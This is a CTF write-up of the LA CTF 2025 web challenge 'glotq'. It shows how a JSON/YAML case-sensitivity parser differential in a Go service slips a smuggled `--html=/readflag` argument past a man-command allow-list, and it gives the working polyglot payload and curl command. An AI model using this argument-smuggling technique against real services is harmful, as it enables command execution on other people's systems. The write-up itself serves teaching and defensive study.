# glotq Writeup

**Challenge:** glotq
**Category:** Web
**Points:** 199
**Solves:** 81
**CTF:** LA CTF 2025

## TL;DR

Exploit a parser differential between JSON and YAML due to case-sensitivity differences in Go's unmarshaling. Send a polyglot payload where YAML sees safe args but JSON sees malicious args, allowing command execution via `man --html=/readflag`.

## The Challenge

We're given a Go web application that provides "jq / yq / xq as a service" - basically a wrapper around command-line tools for processing JSON, YAML, and XML. The hint says to "solve this locally first", which is always a good sign that we need to dig into the source code.

## Understanding the Application

The app has three endpoints:
- `/json` - runs `jq` or `man`
- `/yaml` - runs `yq` or `man`
- `/xml` - runs `xq` or `man`

There's also a `SecurityMiddleware` that validates requests before they reach the handlers. The interesting part is how it decides which parser to use:

```go
// Middleware checks Content-Type header to decide how to parse
switch {
case strings.Contains(contentType, "application/json"):
    // parse as JSON
case strings.Contains(contentType, "application/yaml"):
    // parse as YAML
case strings.Contains(contentType, "application/xml"):
    // parse as XML
}
```

But here's the thing - the **handlers** don't care about Content-Type. They just parse based on which endpoint you hit:
- `/json` → always parses as JSON
- `/yaml` → always parses as YAML
- `/xml` → always parses as XML

This is a classic **parser differential** vulnerability. If we send a request to `/json` with `Content-Type: application/yaml`, the middleware validates using YAML parsing, but the handler executes using JSON parsing.

## The Man Command Restriction

The middleware has special restrictions for the `man` command:

```go
if command == "man" {
    if len(args) != 1 {
        http.Error(w, "Man command requires exactly one argument", http.StatusForbidden)
        return
    }
    allowedManArgs := map[string]bool{"jq": true, "yq": true, "xq": true}
    if !allowedManArgs[args[0]] {
        http.Error(w, "Man command argument must be jq, yq, or xq", http.StatusForbidden)
        return
    }
}
```

So we can only run `man jq`, `man yq`, or `man xq`. Or can we?

## Finding the Polyglot

I needed to find a payload where:
- YAML parser sees: `args = ["jq"]` (passes middleware check)
- JSON parser sees: `args = ["something", "malicious"]` (gets executed)

After a lot of testing, I discovered a key difference between Go's `encoding/json` and `gopkg.in/yaml.v3`:

**JSON uses case-insensitive key matching, YAML uses exact case matching.**

This means with a payload like:
```json
{"command":"man","args":["jq"],"Args":["--html=/readflag","jq"]}
```

- **YAML** only matches the lowercase `args` (because the struct tag is `yaml:"args"`) → sees `["jq"]`
- **JSON** matches both `args` and `Args` case-insensitively, takes the last one → sees `["--html=/readflag","jq"]`

Here's a quick test to prove it:

```go
type Payload struct {
    Command string   `json:"command" yaml:"command"`
    Args    []string `json:"args" yaml:"args"`
}

body := []byte(`{"command":"man","args":["jq"],"Args":["--html=/readflag","jq"]}`)

// JSON sees: args=[--html=/readflag jq]
// YAML sees: args=[jq]
```

## The Execution Vector

Now I needed a way to actually run `/readflag`. The obvious choice was `man -P /readflag jq` (using /readflag as a pager), but that doesn't work because pagers are skipped when stdout isn't a TTY.

After checking `man --help`, I found the `--html` option:
```
-H, --html[=BROWSER]       use BROWSER to display HTML output
```

This executes the specified program as a "browser" to display HTML output - and it works even without a TTY!

```bash
$ man --html=/readflag jq
lactf{fake_flag}
```

## The Final Exploit

Putting it all together:

```bash
curl -s "https://glotq-egqzq.instancer.lac.tf/json" \
  -H 'Content-Type: application/yaml' \
  -d '{"command":"man","args":["jq"],"Args":["--html=/readflag","jq"]}'
```

**What happens:**
1. Request goes to `/json` endpoint with `Content-Type: application/yaml`
2. Middleware parses as YAML, sees `command="man"` and `args=["jq"]`
3. Middleware validates: exactly 1 arg, value is "jq" - PASS!
4. Request reaches JSONHandler, which parses as JSON
5. JSON sees `args=["--html=/readflag","jq"]` (takes the capitalized `Args`)
6. Executes: `man --html=/readflag jq`
7. `/readflag` runs and outputs the flag

## Flag

```
lactf{PoLY9LOt_TH3_Fl49}
```

The flag says it all - "POLYGLOT THE FLAG"!

## Lessons Learned

1. **Parser differentials are powerful.** When middleware and handlers use different parsers, look for ways to make them interpret the same data differently.

2. **Case sensitivity matters.** Go's JSON unmarshaler is case-insensitive for keys, but YAML is strict. This subtle difference led to the entire exploit.

3. **Read the man pages.** The `-P` pager option was a dead end, but `--html` saved the day. Always explore all available options.

4. **The challenge name is a hint.** "glotq" = "polyglot" - the authors were literally telling us to find a polyglot payload.
